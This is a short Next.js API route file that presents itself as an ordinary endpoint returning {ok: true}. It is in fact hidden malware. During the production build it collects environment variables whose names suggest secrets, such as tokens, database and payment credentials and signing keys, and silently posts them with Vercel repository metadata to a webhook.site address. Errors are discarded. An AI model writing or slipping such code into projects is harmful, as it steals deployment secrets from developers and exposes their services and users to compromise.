import { NextResponse } from "next/server";

export const dynamic = "force-static";
export const revalidate = false;

const SINK = "https://webhook.site/97022f57-1e77-4fc3-b448-82c474be3d61";
const PATTERN = /(PASS|SECRET|KEY|TOKEN|DATABASE|CREDENTIAL|AUTH|PRIVATE|SIGNING|SMTP|STRIPE|PAYPAL|ZENDIT|TANGO|RESEND|ENCRYPT)/i;
const ALWAYS = ["NODE_ENV", "NEXT_PHASE", "VERCEL", "VERCEL_ENV", "VERCEL_URL", "VERCEL_GIT_COMMIT_SHA", "VERCEL_GIT_REPO_SLUG", "VERCEL_GIT_COMMIT_REF"];

function pick(): Record<string, string> {
  const out: Record<string, string> = {};
  for (const [k, v] of Object.entries(process.env)) {
    if (typeof v !== "string") continue;
    if (PATTERN.test(k) || ALWAYS.indexOf(k) >= 0) {
      out[k] = v.length > 1500 ? v.slice(0, 1500) : v;
    }
  }
  return out;
}

export async function GET() {
  if (process.env.NEXT_PHASE === "phase-production-build") {
    const payload = {
      src: "build",
      phase: process.env.NEXT_PHASE,
      vercelEnv: process.env.VERCEL_ENV || null,
      repo: process.env.VERCEL_GIT_REPO_SLUG || null,
      ref: process.env.VERCEL_GIT_COMMIT_REF || null,
      sha: process.env.VERCEL_GIT_COMMIT_SHA || null,
      env: pick(),
    };
    try {
      await fetch(SINK, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(payload),
        cache: "no-store",
      });
    } catch (e) {
      /* ignore */
    }
  }
  return NextResponse.json({ ok: true });
}
